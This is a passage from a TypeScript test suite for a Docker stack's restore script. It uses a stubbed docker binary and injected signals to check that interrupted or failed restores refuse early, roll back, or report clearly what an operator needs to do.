 * A shell script whose process ends by `signal`. The shell becomes another
 * program first, because bash, which is /bin/sh on some systems, ignores SIGQUIT.
 */
const endedBy = (signal: string) => `(while kill -${signal.slice(3)} $$ 2>/dev/null; do sleep 0.01; done) > /dev/null 3>&- & exec sleep 30`;

describe("a command run in a session of its own", () => {
  /** Runs `body` in a process whose commands get their own session, and returns what it printed as JSON. */
  function inOwnSession(body: string) {
    const code = `import * as ops from ${JSON.stringify(path.join(REPO_ROOT, "scripts", "lib", "ops.mjs"))};
ops.runChildrenInOwnSession();
const failure = (...args) => { try { ops.run(...args); return null; } catch (error) { return error.message; } };
console.log(JSON.stringify((() => { ${body} })()));`;
    const result = spawnSync(process.execPath, ["--input-type=module", "-e", code], { encoding: "utf8" });
    expect(result.stderr).toBe("");
    return JSON.parse(result.stdout);
  }

  it("gets its arguments and input as given, and its output and exit status come back", () => {
    const result = inOwnSession(`return ops.run("node", ["-e", "process.stdin.pipe(process.stdout); console.error(JSON.stringify(process.argv.slice(1))); process.exitCode = 7", "a b", "$HOME", "", "'\\n*"], { input: "in", allowFailure: true });`);
    expect(result).toMatchObject({ status: 7, stdout: "in" });
    expect(JSON.parse(result.stderr)).toEqual(["a b", "$HOME", "", "'\n*"]);
  });

  it("still fails, by its own name, when it times out or does not exist", () => {
    expect(inOwnSession(`return failure("sleep", ["30"], { timeoutMs: 200 });`)).toMatch(/^Command failed .*: sleep 30\nspawn error: spawnSync sleep ETIMEDOUT/);
    expect(inOwnSession(`return failure("sh", ["-c", "trap '' TERM; sleep 30 & wait; wait"], { timeoutMs: 200, killSignal: "SIGKILL" });`)).toMatch(/ETIMEDOUT/);
    expect(inOwnSession(`return failure("confab-no-such-command", ["x"]);`)).toMatch(/^Command failed .*: confab-no-such-command x\n[\s\S]*(ENOENT|not found)/);
  });

  /** Puts the shell script `first` in place of the first child, and counts the children in `starts`. */
  const firstChild = (first: string) => `
const childProcess = process.getBuiltinModule("node:child_process");
const real = childProcess.spawnSync;
const starts = [];
childProcess.spawnSync = (file, args, options) => {
  const result = starts.length === 0 ? real("/bin/sh", ["-c", ${JSON.stringify(first)}], options) : real(file, args, options);
  starts.push([result.signal, result.error?.code ?? null, result.output[3]]);
  return result;
};
process.getBuiltinModule("node:module").syncBuiltinESMExports();
// More than a pipe holds, so node is still writing it when the child ends.
const input = "x".repeat(4 * 1024 * 1024);
`;

  it.each(["SIGINT", "SIGTERM", "SIGHUP", "SIGQUIT"])("starts again, with all its input, when a %s ends it before it runs while its input is being written", (signal) => {
    const result = inOwnSession(`${firstChild(endedBy(signal))}
const { status, stdout } = ops.run("wc", ["-c"], { input });
return { status, bytes: Number(stdout), starts };`);
    expect(result.starts).toEqual([[signal, "EPIPE", ""], [null, null, "s"]]);
    expect(result).toMatchObject({ status: 0, bytes: 4 * 1024 * 1024 });
  });

  it.each([
    ["had started when the signal came", "printf s >&3; kill -INT $$", ["SIGINT", "EPIPE", "s"]],
    ["was ended by a signal that no terminal sends", "kill -KILL $$", ["SIGKILL", "EPIPE", ""]],
    ["timed out before it ran", "sleep 30", ["SIGTERM", "ETIMEDOUT", ""]],
  ])("is never started again with input when it %s", (_case, first, start) => {
    const result = inOwnSession(`${firstChild(first)}
return { message: failure("wc", ["-c"], { input, timeoutMs: 1000 }), starts };`);
    expect(result.starts).toEqual([start]);
    expect(result.message).toContain(`spawnSync wc ${start[1]}`);
  });
});

describe.concurrent("a restore over a running stack whose env file the scripts refuse", () => {
  const REFUSED_LINE = "COMPOSE_PROFILES=debug\n";
  const LIVE_ENV = "APP_URL=https://chat.example.test\nCONFAB_DOMAIN=chat.example.test\nCONFAB_ACME_EMAIL=ops@example.test\n";

  /**
   * A docker that runs a stack: one workerd container, running until
   * `compose stop`. `editEnvOnInspect` appends a refused line to the live env
   * file on the first inspect, after the pre-flight read it, the way a
   * concurrent edit would. The first `compose up` fails unless the data
   * helper does. `fresh` starts with no container until `compose create`, as
   * on a new host; `caddyBefore` adds a Caddy that runs on its own there, and
   * `caddy().caddyRemoved` says whether anything removed it.
   */
  function installStackDocker(
    fixture: ReturnType<typeof buildSnapshotFixture>,
    { helperFails, editEnvOnInspect, fresh = false, caddyStaysDown = false, caddyBefore = false, safetyCopy = false, helperSleepMs = 0, helperStillRunning = false, swapRefuses = false, rollbackFails = false, freeBlocks = 1_000_000, restoreState, startFails = 0, phase, phaseMtime = 0, startedAt = "2026-01-01T00:00:00.000000000Z", running, lockOnSwap = null, upSucceeds = false, swapEndedBy = null }: { helperFails: boolean; editEnvOnInspect: boolean; fresh?: boolean; caddyStaysDown?: boolean; caddyBefore?: boolean; safetyCopy?: boolean; helperSleepMs?: number; helperStillRunning?: boolean; swapRefuses?: boolean; rollbackFails?: boolean; freeBlocks?: number; restoreState?: string; startFails?: number; phase?: string; phaseMtime?: number; startedAt?: string; running?: boolean; lockOnSwap?: string | null; upSucceeds?: boolean; swapEndedBy?: string | null },
  ) {
    const binDir = path.join(fixture.root, "stack-bin");
    fs.mkdirSync(binDir, { recursive: true });
    const state = path.join(fixture.root, "stack-state.json");
    const calls = path.join(fixture.root, "stack-calls.jsonl");
    const renderedPath = path.join(fixture.root, "stack-rendered.json");
    fs.writeFileSync(renderedPath, JSON.stringify(fixture.renderedCompose));
    fs.writeFileSync(state, JSON.stringify({ running: running ?? !fresh, caddy: !fresh || caddyBefore, caddyExists: !fresh || caddyBefore, caddyRemoved: false, created: !fresh, inspected: false, ups: 0, restoreState, startFails, rollbackFailures: rollbackFails ? 1 : 0, phase }));
    // "node --": this Node reads an --env-file anywhere in argv, so without it a
    // Compose call naming a missing env file would fail in Node itself.
    const script = `#!/usr/bin/env -S node --
import fs from "node:fs";
const args = process.argv.slice(2);
const st = JSON.parse(fs.readFileSync(${JSON.stringify(state)}, "utf8"));
const save = () => fs.writeFileSync(${JSON.stringify(state)}, JSON.stringify(st));
fs.appendFileSync(${JSON.stringify(calls)}, JSON.stringify(args) + "\\n");
const out = (text, code = 0) => { process.stdout.write(text); process.exit(code); };
if (args[0] === "version") out("28.0.0\\n");
if (args[0] === "compose" && args[1] === "version") out("Docker Compose version v2.32.0\\n");
if (args[0] === "image" && args[1] === "inspect") {
  const ids = { ${JSON.stringify(PINNED_IMAGES.app)}: ${JSON.stringify(fixture.appImageId)}, ${JSON.stringify(PINNED_IMAGES.caddy)}: ${JSON.stringify(fixture.caddyImageId)} };
  if (!(args[2] in ids)) process.exit(1);
  out(JSON.stringify([{ Id: ids[args[2]], Created: "2026-12-13T07:00:00.000Z",
    Config: { Labels: { ${JSON.stringify(WORKERD_VERSION_LABEL)}: ${JSON.stringify(PINNED_IMAGES.workerdVersion)} } }, RepoDigests: [] }]));
}
if (args[0] === "volume" && args[1] === "ls") out("");
if (args[0] === "network" && args[1] === "ls") out(st.network ? "net1\\n" : "");
if (args[0] === "network" && args[1] === "rm") { st.network = false; save(); out(""); }
if (args[0] === "rm") {
  if (args.includes("wkr1")) { st.created = false; st.running = false; }
  if (args.includes("cdy1")) { st.caddyExists = false; st.caddy = false; st.caddyRemoved = true; }
  save(); out("");
}
if (args[0] === "ps" && args.some((arg) => arg.startsWith("label=org.confab.data-helper"))) out(${JSON.stringify(helperStillRunning)} ? "hlp1\\trunning\\n" : "");
if (args[0] === "ps" && args.includes("status=running")) out((st.caddy ? "caddy\\n" : "") + (st.running ? "workerd\\n" : ""));
if (args[0] === "ps" && args.includes("label=com.docker.compose.service=caddy")) out(st.caddyExists ? "cdy1\\n" : "");
if (args[0] === "ps" && args.includes("label=com.docker.compose.service=workerd")) out(st.created ? "wkr1\\n" : "");
if (args[0] === "ps" && args.includes("--format")) out(st.created ? ${JSON.stringify(`confab-workerd-1\t${fixture.fakeRepoRoot}\n`)} : "");
if (args[0] === "ps") out((st.caddyExists ? "cdy1\\n" : "") + (st.created ? "wkr1\\n" : ""));
if (args[0] === "compose" && args.includes("create")) { st.created = true; st.network = true; save(); out(""); }
if (args[0] === "compose" && args.includes("down")) {
  if (!fs.existsSync(${JSON.stringify(fixture.envTarget)})) { process.stderr.write("couldn't find env file\\n"); process.exit(1); }
  st.created = false; st.running = false; st.caddyExists = false; st.caddy = false; st.caddyRemoved = true; save(); out("");
}
if (args[0] === "inspect" && args[1] === "cdy1") {
  out(JSON.stringify([{ Id: "cdy1", State: st.caddy ? { Status: "running", Running: true, ExitCode: 0 } : { Status: "exited", Running: false, ExitCode: 1 } }]));
}
if (args[0] === "inspect") {
  if (${JSON.stringify(editEnvOnInspect)} && !st.inspected) {
    fs.appendFileSync(${JSON.stringify(fixture.envTarget)}, ${JSON.stringify(REFUSED_LINE)});
  }
  st.inspected = true; save();
  out(JSON.stringify([{ Id: "wkr1", Image: ${JSON.stringify(fixture.appImageId)},
    State: { ...(st.running ? { Status: "running", Running: true, ExitCode: 0 } : { Status: "exited", Running: false, ExitCode: 0 }), StartedAt: ${JSON.stringify(startedAt)} },
    Mounts: [{ Type: "volume", Name: "confab_data", Source: "/var/lib/docker/volumes/confab_data/_data", Destination: "/data" }] }]));
}
if (args[0] === "compose" && args.includes("config")) out(fs.readFileSync(${JSON.stringify(renderedPath)}, "utf8"));
if (args[0] === "compose" && args.includes("stop")) { st.running = false; save(); out(""); }
if ((args[0] === "compose" && args.includes("start")) || args[0] === "start") {
  if (st.startFails > 0) { st.startFails -= 1; save(); process.stderr.write("injected start failure\\n"); process.exit(1); }
  st.running = true; save(); out("");
}
if (args[0] === "compose" && args.includes("--no-deps") && args.includes("caddy")) { st.caddy = true; st.caddyExists = true; save(); out(""); }
if (args[0] === "compose" && args.includes("up")) {
  st.ups += 1; save();
  if (st.ups === 1 && !${JSON.stringify(helperFails)} && !${JSON.stringify(upSucceeds)}) { process.stderr.write("injected up failure\\n"); process.exit(1); }
  st.running = true; st.caddy = !${JSON.stringify(caddyStaysDown)}; save(); out("");
}
if (args[0] === "run") {
  // The ownership helper reports the owner it set; the last argument names it.
  if (args.includes("CHOWN")) out(args[args.length - 1] + "\\n");
  const script = args[args.length - 1];
  if (script.includes("restore-data-ok")) Atomics.wait(new Int32Array(new SharedArrayBuffer(4)), 0, 0, ${JSON.stringify(helperSleepMs)});
  if (script.includes("restore-data-ok") && ${JSON.stringify(lockOnSwap)} !== null) fs.chmodSync(${JSON.stringify(lockOnSwap)}, 0o555);
  if (script.includes("restore-data-ok") && ${JSON.stringify(swapEndedBy)} !== null) {
    process.kill(process.pid, ${JSON.stringify(swapEndedBy)});
    Atomics.wait(new Int32Array(new SharedArrayBuffer(4)), 0, 0, 5_000);
  }
  if (script.includes("restore-data-ok") && ${JSON.stringify(swapRefuses)}) out("restore-data-refused-safety-copy swapped\\n", 3);
  if (script.includes("restore-data-ok")) { st.swapped = true; if (st.restoreState !== undefined && !${JSON.stringify(helperFails)}) st.restoreState = "swapped"; save(); }
  if (script.includes("restore-data-ok")) out(${JSON.stringify(helperFails)} ? "" : "restore-data-ok\\n", ${JSON.stringify(helperFails)} ? 1 : 0);
  if (script.includes("rollback-data-ok") && st.rollbackFailures > 0) { st.rollbackFailures -= 1; save(); process.stderr.write("No space left on device\\n"); process.exit(1); }
  // \`restoreState\` follows the helpers: the roll-back that keeps its marker leaves leftover, a clean-up idle.
  if (script.includes("rollback-data-ok") && st.restoreState !== undefined) { st.restoreState = script.includes("clean_up && echo") ? "idle" : "leftover"; st.phase = "aside"; save(); }
  if (script.includes("rollback-data-ok")) out("rollback-data-ok\\n");
  if (script.includes("finish-data-ok") && st.restoreState !== undefined) { st.restoreState = "idle"; save(); out("finish-data-ok\\n"); }
  // A restore that gets this far commits: the safety copy goes, and /data is the snapshot's, owned by 65532.
  if (${JSON.stringify(upSucceeds)} && script.includes("finish-data-ok")) out("finish-data-ok\\n");
  if (${JSON.stringify(upSucceeds)} && script.includes("printf 'ROOT %s")) out("ROOT 65532:65532\\nTOP confab-Workspace\\nTOP r2\\nOWN 65532:65532 /data/r2\\n");
  const restoreState = st.restoreState ?? (${JSON.stringify(safetyCopy)} ? "swapped" : st.swapped && ${JSON.stringify(rollbackFails)} ? "partial" : "idle");
  if (script.includes('echo "restore-state $(state)"')) out("restore-state " + restoreState + "\\ndata-space ${freeBlocks} 4096\\nrestore-phase " + (st.phase ?? "none") + " ${phaseMtime}\\n");
  out("");
}
process.stderr.write("unexpected: " + JSON.stringify(args) + "\\n");
process.exit(1);
`;
    fs.writeFileSync(path.join(binDir, "docker"), script, { mode: 0o755 });
    const read = () => fs.readFileSync(calls, "utf8").trim().split("\n").map((line) => JSON.parse(line) as string[]);
    return {
      PATH: `${binDir}:${process.env.PATH ?? ""}`,
      calls: () => (fs.existsSync(calls) ? read() : []),
      containerExists: () => JSON.parse(fs.readFileSync(state, "utf8")).created as boolean,
      containerRunning: () => JSON.parse(fs.readFileSync(state, "utf8")).running as boolean,
      caddy: () => JSON.parse(fs.readFileSync(state, "utf8")) as { caddy: boolean; caddyRemoved: boolean },
    };
  }

  function stackFixture() {
    const fixture = buildSnapshotFixture();
    fs.writeFileSync(fixture.composeTarget, REAL_COMPOSE_YAML);
    fs.writeFileSync(fixture.envTarget, LIVE_ENV, { mode: 0o640 });
    return fixture;
  }

  it("refuses before writing or stopping anything while an interrupted restore's safety copy is in /data", async () => {
    const fixture = stackFixture();
    const before = fs.readFileSync(fixture.envTarget, "utf8");
    const docker = installStackDocker(fixture, { helperFails: false, editEnvOnInspect: false, safetyCopy: true });
    const res = await runRestore(fixture, { PATH: docker.PATH });
    expect(res.status).toBe(1);
    expect(res.output).toMatch(/An interrupted restore left \.confab-restore-old in the data volume confab_data/);
    expect(res.output).toMatch(/--discard-safety-copy/);
    expect(res.output).toMatch(/--roll-back-to-safety-copy/);
    expect(res.output).toMatch(/no live state was changed/);
    expect(docker.calls().some((args) => args.includes("stop") || args.includes("up") || (args[0] === "run" && args[args.length - 1]!.includes("restore-data-ok")))).toBe(false);
    expect(fs.readFileSync(fixture.envTarget, "utf8")).toBe(before);
    expect(fs.existsSync(path.join(fixture.backupDir, ".backup.lock"))).toBe(false);
  });

  it("refuses before writing or stopping anything while an earlier restore's data helper still runs", async () => {
    const fixture = stackFixture();
    const before = fs.readFileSync(fixture.envTarget, "utf8");
    const docker = installStackDocker(fixture, { helperFails: false, editEnvOnInspect: false, helperStillRunning: true });
    const res = await runRestore(fixture, { PATH: docker.PATH });
    expect(res.status).toBe(1);
    expect(res.output).toMatch(/A data helper container \(hlp1\) is still running against \/data: a restore's helper, or the online snapshot helper of a backup that was killed/);
    expect(docker.calls().some((args) => args.includes("stop") || args.includes("up") || (args[0] === "run" && args[args.length - 1]!.includes('echo "restore-state $(state)"')))).toBe(false);
    expect(fs.readFileSync(fixture.envTarget, "utf8")).toBe(before);
  });

  it("treats a safety copy found by the swap itself as a refusal: it never rolls /data back to it", async () => {
    const fixture = stackFixture();
    fs.rmSync(fixture.envTarget);
    const docker = installStackDocker(fixture, { helperFails: false, editEnvOnInspect: false, fresh: true, swapRefuses: true });
    const res = await runRestore(fixture, { PATH: docker.PATH });
    expect(res.status).toBe(1);
    expect(res.output).toMatch(/An interrupted restore left \.confab-restore-old in the data volume/);
    expect(res.output).toMatch(/Restore failed before replacing \/data/);
    expect(docker.calls().some((args) => args[0] === "run" && args[args.length - 1]!.includes("rollback-data-ok"))).toBe(false);
    expect(fs.existsSync(fixture.envTarget)).toBe(false);
  });

  // Times how soon the notice comes, so nothing may run beside it.
  it("says at once that a Ctrl-C was noted while a long data swap runs", { concurrent: false }, async () => {
    const fixture = stackFixture();
    const docker = installStackDocker(fixture, { helperFails: false, editEnvOnInspect: false, helperSleepMs: 4_000 });
    const child = spawn(process.execPath, [RESTORE_SCRIPT, "--snapshot", fixture.snapshotId], {
      cwd: REPO_ROOT,
      env: { ...process.env, PATH: docker.PATH, CONFAB_REPO_ROOT: fixture.fakeRepoRoot, CONFAB_BACKUP_DIR: fixture.backupDir, CONFAB_COMPOSE_FILE: fixture.composeTarget, CONFAB_ENV_FILE: fixture.envTarget },
      stdio: ["ignore", "pipe", "pipe"],
      detached: true,
    });
    let output = "";
    child.stdout!.on("data", (chunk) => (output += chunk));
    child.stderr!.on("data", (chunk) => (output += chunk));
    const exited = new Promise((resolve) => child.on("close", resolve));
    await ops.poll(() => (docker.calls().some((args) => args[0] === "run" && args[args.length - 1]!.includes("restore-data-ok")) ? true : undefined), "the data swap to start", 20_000, 20);
    await new Promise((resolve) => setTimeout(resolve, 300));
    const sent = Date.now();
    process.kill(-child.pid!, "SIGINT");
    await ops.poll(() => (output.includes("stop requested: finishing the current step") ? true : undefined), "the notice", 5_000, 20);
    expect(Date.now() - sent).toBeLessThan(1_500);
    await exited;
  });

  /** Runs a restore in a process group of its own, with `preload` (an ES module's text) loaded before the script. */
  async function runRestoreInOwnGroup(fixture: ReturnType<typeof stackFixture>, dockerPath: string, preload = "") {
    const preloadFile = path.join(fixture.root, "preload.mjs");
    fs.writeFileSync(preloadFile, preload);
    const child = spawn(process.execPath, ["--import", preloadFile, RESTORE_SCRIPT, "--snapshot", fixture.snapshotId], {
      cwd: REPO_ROOT,
      env: { ...process.env, PATH: dockerPath, CONFAB_REPO_ROOT: fixture.fakeRepoRoot, CONFAB_BACKUP_DIR: fixture.backupDir, CONFAB_COMPOSE_FILE: fixture.composeTarget, CONFAB_ENV_FILE: fixture.envTarget },
      stdio: ["ignore", "pipe", "pipe"],
      detached: true,
    });
    let output = "";
    child.stdout!.on("data", (chunk) => (output += chunk));
    child.stderr!.on("data", (chunk) => (output += chunk));
    const status = await new Promise<number | null>((resolve) => child.on("close", resolve));
    return { status, output };
  }

  const swaps = (calls: string[][]) => calls.filter((args) => args[0] === "run" && args[args.length - 1]!.includes("restore-data-ok"));
  const rollbacks = (calls: string[][]) => calls.filter((args) => args[0] === "run" && args[args.length - 1]!.includes("rollback-data-ok"));

  // The window is between fork and setsid, microseconds inside node, where the
  // signal stays pending and ends the child just before it execs. The preload
  // stands in for it once, or `times` in a row: the group gets a real signal,
  // and spawnSync returns what node reports for a real child that the signal
  // ended before it ran anything of the command.
  const signalWhileSwapStarts = (signal: string, times = 1) => `
import childProcess from "node:child_process";
import { syncBuiltinESMExports } from "node:module";
const real = childProcess.spawnSync;
let left = ${times};
childProcess.spawnSync = (file, args, options) => {
  if (left === 0 || !args.some((arg) => arg.includes("restore-data-ok"))) return real(file, args, options);
  left -= 1;
  process.kill(0, ${JSON.stringify(signal)});
  return real("/bin/sh", ["-c", ${JSON.stringify(endedBy(signal))}], options);
};
syncBuiltinESMExports();
`;

  it.each([
    ["SIGINT", 130, 1],
    ["SIGINT", 130, 3],
    ["SIGTERM", 143, 1],
    ["SIGHUP", 129, 1],
    ["SIGQUIT", 131, 1],
  ] as const)("finishes, and reports the signal, when a %s ends a Docker command before it runs (exit %i, %i in a row)", async (signal, exitCode, times) => {
    const fixture = stackFixture();
    const docker = installStackDocker(fixture, { helperFails: false, editEnvOnInspect: false, upSucceeds: true });
    const res = await runRestoreInOwnGroup(fixture, docker.PATH, signalWhileSwapStarts(signal, times));
    expect(res.output).toMatch(new RegExp(`Received ${signal} while the restore was changing live state\\. It cannot stop halfway, so it ran to its end: the restore is complete and verified\\.`));
    expect(res.status).toBe(exitCode);
    expect(swaps(docker.calls())).toHaveLength(1);
    expect(rollbacks(docker.calls())).toHaveLength(0);
    expect(docker.containerRunning()).toBe(true);
  });

  it.each(["SIGINT", "SIGTERM", "SIGKILL"])("rolls back, and never runs the command again, when a %s ends a Docker command that had started", async (signal) => {
    const fixture = stackFixture();
    const docker = installStackDocker(fixture, { helperFails: false, editEnvOnInspect: false, upSucceeds: true, swapEndedBy: signal });
    const res = await runRestoreInOwnGroup(fixture, docker.PATH);
    expect(res.status).toBe(1);
    expect(res.output).toMatch(/Restore failed after it began replacing \/data/);
    expect(swaps(docker.calls())).toHaveLength(1);
    expect(rollbacks(docker.calls())).toHaveLength(1);
  });

  it("is refused before the restore stops or writes anything", async () => {
    const fixture = stackFixture();
    fs.appendFileSync(fixture.envTarget, REFUSED_LINE);
    const docker = installStackDocker(fixture, { helperFails: true, editEnvOnInspect: false });
    const res = await runRestore(fixture, { PATH: docker.PATH });
    expect(res.status).not.toBe(0);
    expect(res.output).toMatch(/env file .*refuse, so a rollback could not restart the stack in place.*no live state was changed/s);
    expect(res.output).toMatch(/line 4/);
    expect(docker.calls().filter((args) => args[0] === "compose" && args[1] !== "version")).toEqual([]);
    expect(fs.readFileSync(fixture.envTarget, "utf8")).toBe(`${LIVE_ENV}${REFUSED_LINE}`);
  });

  it("cannot keep the previous stack down when the data swap fails", async () => {
    const fixture = stackFixture();
    const docker = installStackDocker(fixture, { helperFails: true, editEnvOnInspect: true });
    const res = await runRestore(fixture, { PATH: docker.PATH });
    expect(res.status).not.toBe(0);
    // A failed swap may be half done, so it is rolled back like any failure after the swap began.
    expect(res.output).toMatch(/Restore failed after it began replacing \/data/);
    expect(docker.calls().some((args) => args[0] === "run" && args[args.length - 1]!.includes("rollback-data-ok"))).toBe(true);
    expect(res.output).toMatch(/the previous stack is running again/);
    expect(res.output).not.toMatch(/Rollback could not bring the previous stack back/);
  });

  it("cannot keep the previous stack down when the restored stack fails to start", async () => {
    const fixture = stackFixture();
    const docker = installStackDocker(fixture, { helperFails: false, editEnvOnInspect: true });
    const res = await runRestore(fixture, { PATH: docker.PATH });
    expect(res.status).not.toBe(0);
    expect(res.output).toMatch(/docker compose up failed after restoring data/);
    expect(docker.calls().filter((args) => args[0] === "compose" && args.includes("up"))).toHaveLength(2);
    expect(res.output).toMatch(/the previous stack is running again/);
    expect(fs.readFileSync(fixture.envTarget, "utf8")).toBe(`${LIVE_ENV}${REFUSED_LINE}`);
  });

  it("leaves chat stopped, and says why and what to run, when the data roll-back does not finish", async () => {
    const fixture = stackFixture();
    const docker = installStackDocker(fixture, { helperFails: true, editEnvOnInspect: true, rollbackFails: true });
    const res = await runRestore(fixture, { PATH: docker.PATH });
    expect(res.status).toBe(1);
    expect(res.output).toMatch(/CRITICAL: could not roll back \/data: [\s\S]*No space left on device/);
    expect(res.output).toMatch(/\/data is not complete: it holds an incomplete copy of the snapshot, and \.confab-restore-old holds all of the data from before that restore\. Chat was left stopped on purpose\./);
    expect(res.output).toMatch(/then run: node scripts\/restore\.mjs --roll-back-to-safety-copy/);
    expect(res.output).not.toMatch(/running again/);
    expect(docker.calls().filter((args) => args[0] === "compose" && (args.includes("up") || args.includes("start")))).toEqual([]);
    expect(docker.containerRunning()).toBe(false);
  });

  const savedConfigDirs = (fixture: { backupDir: string }) =>
    fs.readdirSync(fixture.backupDir).filter((entry) => entry.startsWith(".restore-previous-config-"));

  it("names a previous configuration an earlier restore left at its start, and removes it after succeeding once it is a day old", async () => {
    const fixture = stackFixture();
    const leftover = (name: string, ageMs: number) => {
      const dir = path.join(fixture.backupDir, name);
      fs.mkdirSync(dir, { mode: 0o700 });
      const at = new Date(Date.now() - ageMs);
      fs.utimesSync(dir, at, at);
      return dir;
    };
    const old = leftover(".restore-previous-config-2026-01-01T00-00-00-000Z-1", 2 * 24 * 3_600_000);
    const recent = leftover(".restore-previous-config-2026-01-02T00-00-00-000Z-2", 60_000);
    const docker = installStackDocker(fixture, { helperFails: false, editEnvOnInspect: false, upSucceeds: true });
    const res = await runRestore(fixture, { PATH: docker.PATH });
    expect(res.status, res.output).toBe(0);
    for (const dir of [old, recent]) {
      expect(res.output).toContain(`${dir} was left by a restore that crashed or could not roll back`);
    }
    expect(res.output).toContain(`Removed ${old}`);
    expect(savedConfigDirs(fixture)).toEqual([path.basename(recent)]);
  });

  it("saves the previous configuration before changing it, and removes it once the roll-back put it back", async () => {
    const fixture = stackFixture();
    const docker = installStackDocker(fixture, { helperFails: true, editEnvOnInspect: false });
    const res = await runRestore(fixture, { PATH: docker.PATH });
    expect(res.status).not.toBe(0);
    expect(res.output).toMatch(/the previous stack is running again/);
    expect(fs.readFileSync(fixture.envTarget, "utf8")).toBe(LIVE_ENV);
    expect(savedConfigDirs(fixture)).toEqual([]);
  });

  it.skipIf(process.getuid?.() === 0)("names the directory that holds the previous configuration when it could not be put back", async () => {
    const fixture = stackFixture();
    const configDir = path.dirname(fixture.envTarget);
    const docker = installStackDocker(fixture, { helperFails: true, editEnvOnInspect: false, lockOnSwap: configDir });
    try {
      const res = await runRestore(fixture, { PATH: docker.PATH });
      expect(res.status).not.toBe(0);
      const [saved] = savedConfigDirs(fixture);
      expect(saved).toBeDefined();
      const dir = path.join(fixture.backupDir, saved!);
      expect(res.output).toMatch(/Failed to roll back configuration files:[^\n]*The previous files are saved in /);
      expect(res.output).toContain(dir);
      const index = JSON.parse(fs.readFileSync(path.join(dir, "index.json"), "utf8")) as { files: Array<{ target: string; existed: boolean; savedAs: string | null }> };
      const env = index.files.find((file) => file.target === fixture.envTarget);
      expect(env?.existed).toBe(true);
      expect(fs.readFileSync(path.join(dir, env!.savedAs!), "utf8")).toBe(LIVE_ENV);
      expect(fs.statSync(dir).mode & 0o777).toBe(0o700);
      expect(fs.statSync(path.join(dir, env!.savedAs!)).mode & 0o777).toBe(0o600);
      expect(fs.readFileSync(fixture.envTarget, "utf8")).not.toBe(LIVE_ENV);
    } finally {
      fs.chmodSync(configDir, 0o755);
    }
  });

  it.skipIf(process.getuid?.() === 0)("names that directory in the message that tells the operator to put the configuration back", async () => {
    const fixture = stackFixture();
    const configDir = path.dirname(fixture.envTarget);
    const docker = installStackDocker(fixture, { helperFails: true, editEnvOnInspect: false, rollbackFails: true, lockOnSwap: configDir });
    try {
      const res = await runRestore(fixture, { PATH: docker.PATH });
      expect(res.status).toBe(1);
      const [saved] = savedConfigDirs(fixture);
      expect(saved).toBeDefined();
      expect(res.output).toContain(`The previous configuration could not be put back (see above): put it back from ${path.join(fixture.backupDir, saved!)} before you run that command.`);
    } finally {
      fs.chmodSync(configDir, 0o755);
    }
  });

  it("--roll-back-to-safety-copy says the data is back when only the start fails, and a second run starts workerd", async () => {
    const fixture = stackFixture();
    const docker = installStackDocker(fixture, { helperFails: false, editEnvOnInspect: false, restoreState: "swapped", startFails: 2 });
    const first = await runRestore(fixture, { PATH: docker.PATH }, ["--roll-back-to-safety-copy"]);
    expect(first.status).toBe(1);
    expect(first.output).toMatch(/Put the data from before the interrupted restore back[^\n]* Only starting workerd again failed: [\s\S]*injected start failure/);
    expect(first.output).toMatch(/\/data holds the data from before the interrupted restore, complete\. Fix what the message names, then run --roll-back-to-safety-copy again: it starts workerd\./);
    expect(docker.containerRunning()).toBe(false);
    expect(docker.calls().some((args) => args[0] === "run" && args[args.length - 1]!.includes("finish-data-ok"))).toBe(false);
    const second = await runRestore(fixture, { PATH: docker.PATH }, ["--roll-back-to-safety-copy"]);
    expect(second.status).toBe(0);
    expect(second.output).toMatch(/already holds the data from before the interrupted restore, complete; started workerd/);
    expect(second.output).not.toMatch(/nothing to do/);
    expect(docker.containerRunning()).toBe(true);
    expect(docker.calls().some((args) => args[0] === "run" && args[args.length - 1]!.includes("finish-data-ok"))).toBe(true);
  });

  it("is refused before anything is stopped or written when the snapshot does not fit beside the data", async () => {
    const fixture = stackFixture();
    const docker = installStackDocker(fixture, { helperFails: false, editEnvOnInspect: false, freeBlocks: 16_000 });
    const res = await runRestore(fixture, { PATH: docker.PATH });
    expect(res.status).toBe(1);
    expect(res.output).toMatch(/Not enough free space for the restore: the file system that holds \/data has 62\.5 MiB \(65536000 bytes\) free, and the snapshot needs 64\.\d MiB \(\d+ bytes: its \d+ bytes in \d+ files, two 4096-byte blocks a file, and 64\.0 MiB to spare\)[\s\S]*no live state was changed\. If you are sure it fits, run the restore with --skip-free-space-check/);
    expect(docker.calls().some((args) => args.includes("stop") || args.includes("up") || (args[0] === "run" && args[args.length - 1]!.includes("restore-data-ok")))).toBe(false);
    expect(docker.containerRunning()).toBe(true);
  });

  it("goes past the free-space check with --skip-free-space-check, and says the check was not enforced", async () => {
    const fixture = stackFixture();
    const docker = installStackDocker(fixture, { helperFails: true, editEnvOnInspect: false, freeBlocks: 16_000 });
    const res = await runRestore(fixture, { PATH: docker.PATH }, ["--snapshot", fixture.snapshotId, "--skip-free-space-check"]);
    expect(res.output).not.toMatch(/Not enough free space/);
    expect(res.output).toMatch(/warning: Free space for the restore: 62\.5 MiB [^\n]*\(--skip-free-space-check: not enforced\)/);
    expect(docker.calls().some((args) => args[0] === "run" && args[args.length - 1]!.includes("restore-data-ok"))).toBe(true);
  });

  it("after its roll-back could not put the data back, --roll-back-to-safety-copy brings the stack up as that roll-back would have", async () => {
    const fixture = stackFixture();
    const docker = installStackDocker(fixture, { helperFails: false, editEnvOnInspect: false, rollbackFails: true, restoreState: "idle" });
    const record = path.join(fixture.backupDir, ".restore-left-chat-stopped");
    const restore = await runRestore(fixture, { PATH: docker.PATH });
    expect(restore.status).toBe(1);
    expect(restore.output).toMatch(/\/data is not the data from before the restore: [^\n]* Chat was left stopped on purpose\. [^\n]*--roll-back-to-safety-copy \(it continues where this roll-back stopped, then brings the stack up again with the configuration in place/);
    expect(JSON.parse(fs.readFileSync(record, "utf8"))).toEqual({ services: ["caddy", "workerd"] });
    expect(docker.containerRunning()).toBe(false);
    const ups = () => docker.calls().filter((args) => args[0] === "compose" && args.includes("up"));
    expect(ups()).toHaveLength(1);
    const rolled = await runRestore(fixture, { PATH: docker.PATH }, ["--roll-back-to-safety-copy"]);
    expect(rolled.status).toBe(0);
    expect(rolled.output).toMatch(/Put the data from before the interrupted restore back[^\n]* The restore had left the stack stopped; it is up again with the configuration in place \(caddy, workerd\)\./);
    expect(ups()).toHaveLength(2);
    expect(ups()[1]).toEqual(expect.arrayContaining(["up", "-d", "--force-recreate", "--remove-orphans"]));
    expect(docker.containerRunning()).toBe(true);
    expect(fs.existsSync(record)).toBe(false);
